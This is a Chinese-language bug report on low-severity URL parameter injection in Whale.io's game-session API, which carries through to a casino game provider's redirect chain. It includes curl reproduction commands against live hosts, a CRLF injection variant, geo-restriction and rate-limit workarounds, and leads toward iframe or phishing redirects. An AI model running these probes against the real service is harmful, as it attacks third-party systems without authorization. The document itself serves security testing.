# Whale.io /game-session meta.extra_url_params 参数注入（launcher 查询串 → provider 重定向链）

finding: 674 / task#68，vuln_class=parameter-injection，severity=low

## 一、链路

```
玩家前端
  └─ POST https://api.whale.io/game-session
       body: {"currency":"USD","gameCode":"tbg_crash",
              "meta":{"extra_url_params":{<任意键>:<任意值>, "setIframePath":"/x"}}}
       ↓ 200 {"url":"https://launcher-eu1.bigplays.xyz/games/encrypted/launcher?payload=<JWE>&<注入键值原样拼接>"}
聚合商 launcher（bigplays）
  └─ GET 该 url（需非 US 出口）
       ↓ 307 https://crash.turboexplorer.online?cid=hub88-whale&lobby_url=https%3A%2F%2Fwhale.io
            &locale=en&setIframePath=%2Flobby&sub_partner_id=Telegram+Casino&token=<REDACTED>
游戏 provider（turboexplorer）
  └─ ... crash.rmprx.site（最终 iframe/game 域）
```

服务端行为（黑盒归纳）：
- `meta.extra_url_params` 为自由 map，**键名不做白名单**（`a`/`b`/`tab` 等任意键均出现在结果 URL）；
- **值不做过滤**（`currency=WHALE` 非法值仍被拼接；仅 URL 编码）；
- 触发条件：map 中存在 **`setIframePath`** 键时才把整组键值拼到 launcher URL 查询串（JWE payload 之后）；
- 拼接结果被 launcher 接受，注入键随 provider 重定向链继续传递（turboexplorer 的 Location 上可见 `setIframePath`）。

## 二、复现步骤

### 0) 基线
```bash
curl -s --noproxy '*' -X POST https://api.whale.io/game-session \
  -H 'Cookie: token_v2=<valid>' \
  -H 'X-Device: WEB' -H 'X-Lang: en' \
  -H 'Origin: https://whale.io' -H 'Referer: https://whale.io/' \
  -H 'Content-Type: application/json' \
  -d '{"currency":"USD","gameCode":"tbg_crash"}'
```
期望：`200 {"url":"https://launcher-eu1.bigplays.xyz/games/encrypted/launcher?payload=<JWE>&"}`

### 1) 注入
```bash
curl -s --noproxy '*' -X POST https://api.whale.io/game-session \
  -H 'Cookie: token_v2=<valid>' \
  -H 'X-Device: WEB' -H 'X-Lang: en' \
  -H 'Origin: https://whale.io' -H 'Referer: https://whale.io/' \
  -H 'Content-Type: application/json' \
  -d '{"currency":"USD","gameCode":"tbg_crash","meta":{"extra_url_params":{
        "a":"1","b":"2","currency":"WHALE","setIframePath":"/x","tab":"mine"}}}'
```
期望 url 尾部：
```
...payload=<JWE>&a=1&b=2&currency=WHALE&setIframePath=%2Fx&tab=mine
```

判据：任意键名都出现 + 非法值 `currency=WHALE` 未被剔除 ⇒ 无白名单无过滤。

### 2) 追链（必须非美国出口）
```bash
curl -s --noproxy '*' -D - -o /dev/null \
 'https://launcher-eu1.bigplays.xyz/games/encrypted/launcher?payload=<JWE>&a=1&b=2&currency=WHALE&setIframePath=%2Fx&tab=mine'
```
期望：`307` + `Location: https://crash.turboexplorer.online?...&setIframePath=%2Flobby&...`

判据：注入键出现在 provider 的 Location 上 ⇒ 参数确实穿透第三方启动链，不只是 whale 侧回显。

### 3) 影响边界（负面对照，别误报）
| 变体 | 结果 | 结论 |
|---|---|---|
| body `{"currency":"WHALE"}` | 400 `body/currency must be equal to one of the allowed values` | 结算币种由 body 层 ajv 白名单强制，注入的 `currency` 参数无效 |
| `setIframePath` 含 `%0d%0a` | 403 | WAF 拦 CRLF/头注入变体 |
| 自控 `setIframePath=/x` | 被 provider 覆盖为 `/lobby` 或保留 | 仅证明参数可注入，未证明可实际改 iframe 落地（需配合 provider 的具体键语义再验） |

## 三、影响与定位

- 可用性：向 provider 注入任意启动参数（`setIframePath`、`currency`、任意自定义键），具备 iframe 路径劫持/钓鱼重定向的**参数面**。
- 未打通：不能改 whale 侧结算币种/余额，不能越权开新会话（仍需有效玩家会话）。severity=low 合理。
- 后续可测方向：找 provider 文档里会影响跳转目标/皮肤/包名的键；对 launcher 的 JWE 做解密以确认参数是否参与签名；换 provider（非 turboexplorer）验证键是否被转发。

## 四、失败原因速查

| 现象 | 原因 |
|---|---|
| 401/403 | token_v2 失效；缺 X-Device/X-Lang；Origin/Referer 不是 whale.io |
| 400 `body/currency must be equal...` | 币种不在允许列表（与注入无关，先修基线） |
| 返回 url 里没有注入参数 | 漏传 `setIframePath` 键（触发条件） |
| GET launcher 403/9B 页 | 美国出口被 provider 地域限制，换非 US（如 HK）出口 |
| launcher 有注入键、provider Location 没有 | 该 provider 不转发该键，换游戏/供应商复测 |
| 高频 429 | 串行 ≥1.5s/请求，固定同一出口 |

## 五、原始报文位置（本机）

`data/tasks/68/i21612/probe_gs*.json`、`launcher_hk.html`、`provider2.html`
